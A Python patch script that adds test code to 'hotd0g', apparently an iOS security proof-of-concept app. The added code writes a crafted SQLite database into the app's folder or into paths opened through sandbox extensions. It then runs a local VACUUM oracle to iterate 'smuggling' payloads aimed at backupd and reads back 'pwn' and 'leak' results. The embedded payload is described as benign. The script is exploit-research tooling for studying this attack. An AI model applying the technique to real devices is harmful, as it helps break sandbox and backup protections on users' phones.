#!/usr/bin/env python3
"""
patch_hotd0g.py - add the test-only SQLite buttons to hotd0g:
  * "Write benign_smuggle.db to Documents" / "Delete benign_smuggle.db"
  * "Write test DB to Target Path" / "Delete test DB at Target Path"
  * "Run VACUUM test (Documents)" : in-app VACUUM oracle (payload iteration
    without a Windows backup cycle; NOT a proof of what backupd does)

Usage:
    python3 patch_hotd0g.py [path-to-hotd0g-source]

[path-to-hotd0g-source] can be:
  * the folder that contains ContentView.swift / Hotd0gShim.m / Hotd0gShim.h
    (normally <hotd0g>/poc/hotd0g),
  * <hotd0g>/poc,
  * or the hotd0g repo root.
If omitted, the script tries research/upstream/hotd0g/poc/hotd0g next to this
file (workspace layout).

What it changes (3 files, originals saved as *.pre-smuggle-test.bak):
  * Hotd0gShim.h : declares hd_write(NSString *path, NSData *data) and
    hd_vacuum_test(NSString *path)
  * Hotd0gShim.m : implements hd_write() with open(O_WRONLY|O_CREAT|O_TRUNC)+write
    and hd_vacuum_test() (dlopen'd /usr/lib/libsqlite3.dylib: READONLY open,
    "VACUUM main INTO <path>.vacuum", reopen the output copy with
    writable_schema=ON, read pwn and leak rows, delete the copy)
  * ContentView.swift : adds a "Test SQLite (VACUUM smuggling)" section with the
    buttons, a "Copy log" button next to "Clear" in the Log section (copies the
    whole log to the clipboard via UIPasteboard), and embeds
    lab/tests/benign_smuggle.db as base64 (BENIGN_SMUGGLE_B64).
The DB is benign: during a backup, VACUUM only executes SELECT 42 to create a
table pwn(v) in the compacted copy.  No memory-corruption content (no FTS5).
The source tree is NOT modified in place unless you pass its path; a copy of
the upstream repo can be patched freely.  hotd0g is GPL-3.0: this patch is
offered under the same license.

Upgrade: re-running the script on a tree patched with an older version adds the
missing pieces only (idempotent): Test B v2 (no VACUUM runner) gets the runner
added; a tree with the first v3 runner (commit 7140606, in-place `VACUUM;` and a
broken read-back) gets the fixed runner; an old tree without the Copy log
button gets the button.
"""
import os
import re
import shutil
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
B64_PATH = os.path.join(HERE, "benign_smuggle.b64")
ORIG_SHA256 = "d6b00a42790af5ebd65910669d36f43e343b44e22793db575043a99a3f7e16ce"
MARKER = "benign-smuggle test"

SECTION = '''
                // BEGIN benign-smuggle test
                Section("Test SQLite (VACUUM smuggling)") {
                    Button("Write benign_smuggle.db to Documents") { writeBenignSmuggleDB() }
                    Button("Delete benign_smuggle.db") { deleteBenignSmuggleDB() }
                    Button("Write test DB to Target Path") { writeSmuggleDBToTargetPath() }
                    Button("Delete test DB at Target Path") { deleteSmuggleDBAtTargetPath() }
                    Button("Run VACUUM test (Documents)") { runVacuumTest() }
                }
                // END benign-smuggle test
'''

FUNCS_CORE = '''    // BEGIN benign-smuggle test
    // Test-only: write a crafted SQLite DB into THIS app's own Documents folder.
    // The DB is benign: during backup VACUUM it only runs SELECT 42.
    func writeBenignSmuggleDB() {
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        let p = docs.appendingPathComponent("benign_smuggle.db").path
        guard let data = Data(base64Encoded: BENIGN_SMUGGLE_B64, options: .ignoreUnknownCharacters) else {
            console.append("test db: bad embedded base64")
            return
        }
        let r = asDict(hd_write(p, data))
        console.append("test db: write ok=\\(r.bool("ok")) errno=\\(r["errnoValue"] ?? "?") bytes=\\(r["size"] ?? "?")")
        console.append("test db: path=\\(p)")
        let st = asDict(hd_status(p))
        console.append("test db: exists=\\(st.bool("exists")) size=\\(st["size"] ?? "?") writable=\\(st.bool("writable"))")
    }

    func deleteBenignSmuggleDB() {
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        let p = docs.appendingPathComponent("benign_smuggle.db").path
        do {
            try FileManager.default.removeItem(atPath: p)
            console.append("test db: removed \\(p)")
        } catch {
            console.append("test db: remove failed: \\(error.localizedDescription)")
        }
    }

    // Write/delete the same benign DB at the Target Path field (Media, Library, ...).
    // Run the matching Reach first (photos for Media, fid= for Library) so the
    // consumed sandbox extension covers the path. Benign DB only, nothing else.
    func targetSmugglePath() -> String? {
        var base = path.trimmingCharacters(in: .whitespacesAndNewlines)
        while base.hasSuffix("/") { base.removeLast() }
        guard !base.isEmpty else {
            console.append("test db@target: Target Path is empty")
            return nil
        }
        return base + "/benign_smuggle.db"
    }

    func writeSmuggleDBToTargetPath() {
        guard let p = targetSmugglePath() else { return }
        guard let data = Data(base64Encoded: BENIGN_SMUGGLE_B64, options: .ignoreUnknownCharacters) else {
            console.append("test db@target: bad embedded base64")
            return
        }
        let r = asDict(hd_write(p, data))
        console.append("test db@target: write ok=\\(r.bool("ok")) errno=\\(r["errnoValue"] ?? "?") bytes=\\(r["size"] ?? "?")")
        console.append("test db@target: path=\\(p)")
        let st = asDict(hd_status(p))
        console.append("test db@target: exists=\\(st.bool("exists")) size=\\(st["size"] ?? "?") writable=\\(st.bool("writable"))")
    }

    func deleteSmuggleDBAtTargetPath() {
        guard let p = targetSmugglePath() else { return }
        do {
            try FileManager.default.removeItem(atPath: p)
            console.append("test db@target: removed \\(p)")
        } catch {
            console.append("test db@target: remove failed: \\(error.localizedDescription)")
        }
    }

'''

RUN_FUNC = '''    // Run VACUUM locally on the written test DB: READONLY source, "VACUUM main
    // INTO <name>.vacuum" (same sqlite path as backupd), then read the smuggled
    // results with writable_schema=ON in the output copy (deleted afterwards).
    // Payload iteration without a Windows backup cycle; the source DB is not
    // modified. The crash oracle is never vacuumed here.
    func runVacuumTest() {
        let docs = FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
        let p = docs.appendingPathComponent("benign_smuggle.db").path
        if p.contains("crash_rtree") {
            console.append("test vac: crash oracle — skipped in-app (C2 stays a backup test)")
            return
        }
        if !FileManager.default.fileExists(atPath: p) {
            console.append("test vac: no test db in Documents (\\(p)) — press the Write button first")
            return
        }
        let r = asDict(hd_vacuum_test(p))
        console.append("test vac: file=\\(p)")
        console.append("test vac: open ok=\\(r.bool("ok")) rc=\\(r["openRc"] ?? "?") err=\\(r["error"] ?? "-")")
        console.append("test vac: VACUUM rc=\\(r["vacuumRc"] ?? "?") err=\\(r["vacuumErr"] ?? "-")")
        console.append("test vac: ws rc=\\(r["wsRc"] ?? "?") err=\\(r["wsErr"] ?? "-")")
        console.append("test vac: pwn=\\(r["pwn"] ?? "?")")
        console.append("test vac: pwnRaw=\\(r["pwnRaw"] ?? "-")")
        console.append("test vac: leak=\\(r["leak"] ?? "?")")
    }
'''

FUNCS = FUNCS_CORE + RUN_FUNC + '''    // END benign-smuggle test

'''

SECTION_ANCHOR = '                Section("Log") {'
FUNC_ANCHOR = '    /// Prove the reach: resolve the path, then list it, read one file, and show the'
H_ANCHOR = 'NSDictionary *hd_read(NSString *path, unsigned long long offset, unsigned long long maxBytes);'

WRITE_M = '''
#pragma mark - benign-smuggle test helper (writes a file)

NSDictionary *hd_write(NSString *path, NSData *data) {
    const char *p = path ? path.fileSystemRepresentation : NULL;
    if (!p || !data) return @{ @"ok": @NO, @"errnoValue": @(EINVAL) };
    int fd = open(p, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) return @{ @"ok": @NO, @"errnoValue": @(errno) };
    const uint8_t *bytes = (const uint8_t *)data.bytes;
    size_t left = (size_t)data.length, done = 0;
    while (left > 0) {
        ssize_t n = write(fd, bytes + done, left);
        if (n <= 0) {
            int e = errno;
            close(fd);
            unlink(p);
            return @{ @"ok": @NO, @"errnoValue": @(e) };
        }
        done += (size_t)n;
        left -= (size_t)n;
    }
    fsync(fd);
    close(fd);
    return @{ @"ok": @YES, @"errnoValue": @0, @"size": @(data.length) };
}
'''

VACUUM_M = '''
#pragma mark - benign-smuggle test helper (VACUUM runner, dlopen'd sqlite3)

// Run VACUUM on a test DB and read back the smuggled results — the same sqlite
// path backupd uses (open READONLY, "VACUUM main INTO <path>.vacuum"), executed
// in-app so payloads can be iterated without a Windows backup cycle. The source
// DB is not modified. The output copy is reopened with writable_schema=ON (a
// normal open fails on the duplicate pwn names: "malformed database schema
// (pwn) - table pwn already exists", checked in lab with SQLite 3.54) and is
// deleted after reading. System libsqlite3 is dlopen'd (no link-time change,
// same pattern as the dlopen probes above). The crash oracle is never opened.
static void *g_vac_hs = NULL;
static int (*g_vac_open)(const char *, void **, int, const char *);
static int (*g_vac_exec)(void *, const char *, int (*)(void *, int, char **, char **), void *, char **);
static int (*g_vac_close)(void *);
static int (*g_vac_gettable)(void *, const char *, char ***, int *, int *, char **);
static void (*g_vac_freetable)(char **);
static void (*g_vac_free)(void *);
static const char *(*g_vac_errmsg)(void *);

static int hd_vac_dummy_cb(void *a, int b, char **c, char **d) {
    (void)a; (void)b; (void)c; (void)d; return 0;
}

// --- raw reader: parse the pwn table's leaf page straight from bytes.
// iOS ignores PRAGMA writable_schema=ON (exec rc=0 but reads still fail with
// "table pwn already exists"), so the sqlite path is unusable on-device; the
// output file itself is plain SQLite, so parse page 4 (victim=2, junk=3,
// pwn=4 for this payload) as a table-leaf btree and pull out the text cells.
static uint64_t hd_vac_varint(const uint8_t *p, int *adv) {
    uint64_t v = 0;
    for (int i = 0; i < 9; i++) {
        uint8_t x = p[i];
        if (i == 8) { v = (v << 8) | x; *adv = 9; return v; }
        v = (v << 7) | (x & 0x7F);
        if (!(x & 0x80)) { *adv = i + 1; return v; }
    }
    return v;
}

static NSString *hd_vac_raw_pwn(NSString *path) {
    NSData *d = [NSData dataWithContentsOfFile:path];
    if (!d || d.length < 4096) return @"raw: file read fail";
    const uint8_t *b = (const uint8_t *)d.bytes;
    long len = (long)d.length;
    int ps = (b[16] << 8) | b[17];
    if (ps == 1) ps = 65536;
    if (ps < 512 || ps > 65536) return @"raw: bad page size";
    int pageNo = 4;  // pwn rootpage for this payload
    if ((long)pageNo * ps > len) return @"raw: page4 out of range";
    const uint8_t *pg = b + ((long)pageNo - 1) * ps;
    if (pg[0] != 0x0D) return [NSString stringWithFormat:@"raw: page type 0x%02X (want 0x0D)", pg[0]];
    int cells = (pg[3] << 8) | pg[4];
    NSMutableArray *texts = [NSMutableArray array];
    for (int i = 0; i < cells && i < 64; i++) {
        int coff = (pg[8 + 2 * i] << 8) | pg[8 + 2 * i + 1];
        if (coff <= 0 || coff + 3 >= ps) continue;
        const uint8_t *c = pg + coff;
        int a1 = 0; uint64_t plen = hd_vac_varint(c, &a1);
        int a2 = 0; hd_vac_varint(c + a1, &a2);
        const uint8_t *rec = c + a1 + a2;
        if (plen < 2 || (long)(a1 + a2 + plen) > ps - coff) continue;
        int rpos = 0; uint64_t hsz = hd_vac_varint(rec, &rpos);
        if (hsz < (uint64_t)rpos || hsz > plen) continue;
        uint64_t tpos = (uint64_t)rpos;
        uint64_t types[32]; int ntypes = 0;
        while (tpos < hsz && ntypes < 32) {
            int adv = 0; uint64_t t = hd_vac_varint(rec + tpos, &adv);
            tpos += adv; types[ntypes++] = t;
        }
        uint64_t vpos = hsz;
        for (int t = 0; t < ntypes; t++) {
            uint64_t st = types[t];
            if (st >= 13 && (st & 1)) {
                uint64_t n = (st - 13) / 2;
                if (vpos + n <= plen && vpos + n <= (uint64_t)ps) {
                    NSString *s = [[NSString alloc] initWithBytes:rec + vpos length:(NSUInteger)n encoding:NSUTF8StringEncoding];
                    if (s) [texts addObject:s];
                }
                vpos += n;
            } else if (st >= 12 && !(st & 1)) { vpos += (st - 12) / 2; }
            else if (st == 0) { }
            else if (st >= 1 && st <= 6) { static const int sz[] = {0,1,2,3,4,6,8}; vpos += sz[st]; }
            else if (st == 7) { vpos += 8; }
            else if (st == 8 || st == 9) { }
        }
    }
    return texts.count ? [texts componentsJoinedByString:@" | "] : @"raw: no text cells";
}

static NSString *hd_vac_read(void *db, const char *sql) {
    char **res = NULL;
    int nr = 0, nc = 0;
    char *err = NULL;
    int rc = g_vac_gettable(db, sql, &res, &nr, &nc, &err);
    if (rc != 0 || !res) {
        NSString *s = err ? [NSString stringWithUTF8String:err] : nil;
        if (err) g_vac_free(err);
        if (res) g_vac_freetable(res);
        return [NSString stringWithFormat:@"error: %@", s ?: @"query failed"];
    }
    if (err) g_vac_free(err);
    NSMutableArray *rows = [NSMutableArray array];
    for (int i = 1; i <= nr; i++) {  // row 0 = column headers
        const char *cell = res[i * nc];
        [rows addObject: cell ? [NSString stringWithUTF8String:cell] : @"NULL"];
    }
    g_vac_freetable(res);
    return rows.count ? [rows componentsJoinedByString:@" | "] : @"(0 rows)";
}

NSDictionary *hd_vacuum_test(NSString *path) {
    const char *p = path ? path.fileSystemRepresentation : NULL;
    if (!p) return @{ @"ok": @NO, @"error": @"null path" };
    if (!g_vac_hs) {
        g_vac_hs = dlopen("/usr/lib/libsqlite3.dylib", RTLD_LAZY);
        if (g_vac_hs) {
            g_vac_open = (int (*)(const char *, void **, int, const char *))dlsym(g_vac_hs, "sqlite3_open_v2");
            g_vac_exec = (int (*)(void *, const char *, int (*)(void *, int, char **, char **), void *, char **))dlsym(g_vac_hs, "sqlite3_exec");
            g_vac_close = (int (*)(void *))dlsym(g_vac_hs, "sqlite3_close");
            g_vac_gettable = (int (*)(void *, const char *, char ***, int *, int *, char **))dlsym(g_vac_hs, "sqlite3_get_table");
            g_vac_freetable = (void (*)(char **))dlsym(g_vac_hs, "sqlite3_free_table");
            g_vac_free = (void (*)(void *))dlsym(g_vac_hs, "sqlite3_free");
            g_vac_errmsg = (const char *(*)(void *))dlsym(g_vac_hs, "sqlite3_errmsg");
        }
    }
    if (!g_vac_hs || !g_vac_open || !g_vac_exec || !g_vac_close || !g_vac_gettable || !g_vac_freetable || !g_vac_free || !g_vac_errmsg)
        return @{ @"ok": @NO, @"error": @"sqlite3 dlopen/dlsym failed" };
    NSString *out = [NSString stringWithFormat:@"%s.vacuum", p];
    const char *op = out.fileSystemRepresentation;
    unlink(op);
    void *db = NULL;
    int rc = g_vac_open(p, &db, 1 /* SQLITE_OPEN_READONLY */, NULL);
    if (rc != 0 || !db) {
        NSString *msg = (db && g_vac_errmsg) ? [NSString stringWithUTF8String:g_vac_errmsg(db)] : nil;
        if (db) g_vac_close(db);
        return @{ @"ok": @NO, @"openRc": @(rc), @"vacuumRc": @(-1), @"vacuumErr": @"-",
                  @"pwn": @"-", @"leak": @"-", @"error": msg ?: @"open failed" };
    }
    NSMutableString *esc = [NSMutableString string];
    for (const char *q = op; *q; q++) {
        if (*q == '\\'') [esc appendString:@"''"]; else [esc appendFormat:@"%c", *q];
    }
    NSString *sql = [NSString stringWithFormat:@"VACUUM main INTO '%@'", esc];
    char *err = NULL;
    rc = g_vac_exec(db, sql.UTF8String, hd_vac_dummy_cb, NULL, &err);
    NSString *vErr = @"-";
    if (err && *err) {
        vErr = [NSString stringWithUTF8String:err] ?: @"?";
    }
    if (err) g_vac_free(err);
    g_vac_close(db);

    NSString *pwn = @"-";
    NSString *leak = @"-";
    int wsrc = -1;
    NSString *wsMsg = @"n/a";
    struct stat st;
    if (rc == 0 && stat(op, &st) == 0 && st.st_size > 0) {
        void *db2 = NULL;
        int rc2 = g_vac_open(op, &db2, 2 /* SQLITE_OPEN_READWRITE */, NULL);
        if (rc2 == 0 && db2) {
            char *wserr = NULL;
            wsrc = g_vac_exec(db2, "PRAGMA writable_schema=ON", hd_vac_dummy_cb, NULL, &wserr);
            if (wserr) {
                wsMsg = [NSString stringWithUTF8String:wserr] ?: @"?";
                g_vac_free(wserr);
            } else {
                wsMsg = @"-";
            }
            pwn = hd_vac_read(db2, "SELECT v FROM pwn ORDER BY rowid");
            leak = hd_vac_read(db2, "SELECT v FROM leak ORDER BY rowid");
            g_vac_close(db2);
        } else {
            if (db2) g_vac_close(db2);
            pwn = @"open of VACUUM output failed";
            leak = pwn;
        }
    } else if (rc == 0) {
        pwn = @"no VACUUM output file";
        leak = pwn;
    }
    NSString *pwnRaw = @"-";
    if (rc == 0) pwnRaw = hd_vac_raw_pwn(out);
    unlink(op);
    return @{
        @"ok": @(rc == 0),
        @"openRc": @0,
        @"vacuumRc": @(rc),
        @"vacuumErr": vErr,
        @"wsRc": @(wsrc),
        @"wsErr": wsMsg ?: @"-",
        @"pwnRaw": pwnRaw ?: @"-",
        @"pwn": pwn ?: @"?",
        @"leak": leak ?: @"?",
    };
}
'''

# --- upgrade anchors (add the VACUUM runner / Copy log button to older trees)
RUNNER_BUTTON = '                    Button("Run VACUUM test (Documents)") { runVacuumTest() }\n'
SWIFT_BUTTON_ANCHOR = '                    Button("Delete test DB at Target Path") { deleteSmuggleDBAtTargetPath() }\n'
H_RUNNER_LINE = 'NSDictionary *hd_vacuum_test(NSString *path);  // benign-smuggle VACUUM runner (dlopen sqlite3)\n'
H_WRITE_RE = r"NSDictionary \*hd_write\(NSString \*path, NSData \*data\);[^\n]*\n"
OLD_RUN_PRAGMA = "\n#pragma mark - benign-smuggle test helper (VACUUM runner, dlopen'd sqlite3)"
OLD_FUNC_RE = re.compile(r"    // Run VACUUM locally on a written test DB.*?\n    // END benign-smuggle test\n", re.S)

# --- Copy log button (next to Clear in the Log section)
COPY_OLD = '                    Button("Clear") { console.output = "" }\n'
COPY_NEW = ('                    HStack {\n'
            '                        Button("Copy log") { copyLog() }\n'
            '                        Button("Clear") { console.output = "" }\n'
            '                    }\n')
COPY_FUNC = '''    func copyLog() {
        UIPasteboard.general.string = console.output
    }

'''


def find_src(arg):
    candidates = []
    if arg:
        a = os.path.abspath(arg)
        candidates = [a, os.path.join(a, "poc", "hotd0g"), os.path.join(a, "hotd0g")]
    else:
        here = HERE
        candidates = [
            os.path.normpath(os.path.join(here, "..", "..", "research", "upstream", "hotd0g", "poc", "hotd0g")),
        ]
    for c in candidates:
        if os.path.isfile(os.path.join(c, "ContentView.swift")) and os.path.isfile(os.path.join(c, "Hotd0gShim.m")):
            return c
    sys.exit("ERROR: hotd0g source folder not found. Pass the folder containing ContentView.swift and Hotd0gShim.m")


def backup_once(path):
    bak = path + ".pre-smuggle-test.bak"
    if not os.path.exists(bak):
        shutil.copy2(path, bak)


def wrap96(s, width=96):
    return "\n".join(s[i:i + width] for i in range(0, len(s), width))


def detect_db_name(swift_text):
    # Most frequent embedded-DB name (old v3 trees mention testc_crash_rtree.db /
    # testc_leak.db in extra strings: pick the name the buttons actually use).
    best, bestn = "benign_smuggle.db", -1
    for n in ("benign_smuggle.db", "testc_leak.db", "testc_crash_rtree.db"):
        c = swift_text.count(n)
        if c > bestn:
            best, bestn = n, c
    return best


def ensure_runner(src, db_name=None):
    """Add (or upgrade) the VACUUM runner in a Test-B-patched tree (idempotent).
    Handles trees without the runner (Test B v2 / C1) and trees carrying the
    first v3 runner (commit 7140606: in-place VACUUM; + broken read-back) — the
    old runVacuumTest()/hd_vacuum_test() are replaced by the fixed versions.
    db_name = embedded DB file name for runVacuumTest() (default: detected).
    Returns the list of files changed."""
    changed = []
    name = db_name or detect_db_name(open(os.path.join(src, "ContentView.swift"), encoding="utf-8").read())
    new_func = RUN_FUNC.replace("benign_smuggle.db", name)
    # --- ContentView.swift: button + runVacuumTest()
    p = os.path.join(src, "ContentView.swift")
    s = open(p, "r", encoding="utf-8").read()
    if "runVacuumTest" not in s:
        if SWIFT_BUTTON_ANCHOR not in s or FUNC_ANCHOR not in s:
            sys.exit("ERROR: anchors for the VACUUM runner not found in ContentView.swift")
        backup_once(p)
        s = s.replace(SWIFT_BUTTON_ANCHOR, SWIFT_BUTTON_ANCHOR + RUNNER_BUTTON, 1)
        end_anchor = '    // END benign-smuggle test\n\n' + FUNC_ANCHOR
        if end_anchor not in s:
            sys.exit("ERROR: END anchor for the VACUUM runner not found in ContentView.swift")
        s = s.replace(end_anchor, '\n' + new_func + end_anchor, 1)
        open(p, "w", encoding="utf-8").write(s)
        changed.append("ContentView.swift")
    elif "READONLY source" not in s:
        # old v3 (7140606) runVacuumTest(): replace the whole function
        m = OLD_FUNC_RE.search(s)
        if not m:
            sys.exit("ERROR: old v3 runVacuumTest() found but its block could not be located")
        backup_once(p)
        s = s[:m.start()] + new_func + "    // END benign-smuggle test\n" + s[m.end():]
        open(p, "w", encoding="utf-8").write(s)
        changed.append("ContentView.swift")
    # --- Hotd0gShim.h: declaration
    p = os.path.join(src, "Hotd0gShim.h")
    s = open(p, "r", encoding="utf-8").read()
    if "hd_vacuum_test" not in s:
        m = re.search(H_WRITE_RE, s)
        if not m:
            sys.exit("ERROR: hd_write declaration anchor not found in Hotd0gShim.h")
        backup_once(p)
        s = s[:m.end()] + H_RUNNER_LINE + s[m.end():]
        open(p, "w", encoding="utf-8").write(s)
        changed.append("Hotd0gShim.h")
    # --- Hotd0gShim.m: implementation
    p = os.path.join(src, "Hotd0gShim.m")
    s = open(p, "r", encoding="utf-8").read()
    if "hd_vacuum_test" not in s:
        backup_once(p)
        if not s.endswith("\n"):
            s += "\n"
        s += VACUUM_M
        open(p, "w", encoding="utf-8").write(s)
        changed.append("Hotd0gShim.m")
    elif "VACUUM main INTO" not in s:
        # old v3 (7140606) hd_vacuum_test(): in-place VACUUM;, broken read-back
        idx = s.find(OLD_RUN_PRAGMA)
        if idx < 0:
            sys.exit("ERROR: old v3 hd_vacuum_test() found but its block could not be located")
        backup_once(p)
        s = s[:idx] + VACUUM_M
        open(p, "w", encoding="utf-8").write(s)
        changed.append("Hotd0gShim.m")
    return changed


def ensure_copy_button(src):
    """Add the 'Copy log' button + copyLog() next to 'Clear' (idempotent).
    Returns the list of files changed."""
    p = os.path.join(src, "ContentView.swift")
    s = open(p, "r", encoding="utf-8").read()
    if "Copy log" in s:
        return []
    if COPY_OLD not in s or FUNC_ANCHOR not in s:
        sys.exit("ERROR: anchors for the Copy log button not found in ContentView.swift")
    backup_once(p)
    if "import UIKit" not in s:
        if "import SwiftUI\n" not in s:
            sys.exit("ERROR: import SwiftUI anchor not found in ContentView.swift")
        s = s.replace("import SwiftUI\n", "import SwiftUI\nimport UIKit\n", 1)
    s = s.replace(COPY_OLD, COPY_NEW, 1)
    s = s.replace(FUNC_ANCHOR, COPY_FUNC + FUNC_ANCHOR, 1)
    open(p, "w", encoding="utf-8").write(s)
    return ["ContentView.swift"]

def main():
    src = find_src(sys.argv[1] if len(sys.argv) > 1 else None)
    with open(B64_PATH, "r", encoding="ascii") as f:
        b64 = "".join(f.read().split())
    print("hotd0g source:", src)
    print("embedded DB   : %d base64 chars (benign_smuggle.db sha256 %s)" % (len(b64), ORIG_SHA256))

    # --- Hotd0gShim.h
    p = os.path.join(src, "Hotd0gShim.h")
    s = open(p, "r", encoding="utf-8").read()
    if MARKER in s:
        print("Hotd0gShim.h already patched")
    else:
        if H_ANCHOR not in s:
            sys.exit("ERROR: anchor not found in Hotd0gShim.h")
        backup_once(p)
        s = s.replace(H_ANCHOR, H_ANCHOR + "\nNSDictionary *hd_write(NSString *path, NSData *data);  // benign-smuggle test helper"
                      + "\n" + H_RUNNER_LINE.rstrip("\n"), 1)
        open(p, "w", encoding="utf-8").write(s)
        print("patched", p)

    # --- Hotd0gShim.m
    p = os.path.join(src, "Hotd0gShim.m")
    s = open(p, "r", encoding="utf-8").read()
    if MARKER in s:
        print("Hotd0gShim.m already patched")
    else:
        backup_once(p)
        if not s.endswith("\n"):
            s += "\n"
        s += WRITE_M + VACUUM_M
        open(p, "w", encoding="utf-8").write(s)
        print("patched", p)

    # --- ContentView.swift
    p = os.path.join(src, "ContentView.swift")
    s = open(p, "r", encoding="utf-8").read()
    if MARKER in s:
        print("ContentView.swift already patched")
    else:
        if SECTION_ANCHOR not in s or FUNC_ANCHOR not in s:
            sys.exit("ERROR: anchors not found in ContentView.swift")
        backup_once(p)
        s = s.replace(SECTION_ANCHOR, SECTION.lstrip("\n") + "\n" + SECTION_ANCHOR, 1)
        s = s.replace(FUNC_ANCHOR, FUNCS + FUNC_ANCHOR, 1)
        if not s.endswith("\n"):
            s += "\n"
        s += ('\n// BEGIN benign-smuggle test\n'
              '// Base64 of lab/tests/benign_smuggle.db (sha256 %s).\n'
              '// Test-only, benign: VACUUM of this DB only executes SELECT 42.\n'
              'private let BENIGN_SMUGGLE_B64 = """\n%s\n"""\n'
              '// END benign-smuggle test\n') % (ORIG_SHA256, wrap96(b64))
        open(p, "w", encoding="utf-8").write(s)
        print("patched", p)

    # --- upgrade: add the VACUUM runner / Copy log button to older trees
    vac = ensure_runner(src)
    if vac:
        print("VACUUM runner : added/upgraded in " + ", ".join(vac))
    cp = ensure_copy_button(src)
    if cp:
        print("Copy log btn  : added to " + ", ".join(cp))

    print("done. Rebuild/reinstall hotd0g (e.g. `xtool-beta dev run --scheme hotd0g`),")
    print("open the app, press 'Write benign_smuggle.db to Documents', then 'Run VACUUM test (Documents)'.")


if __name__ == "__main__":
    main()
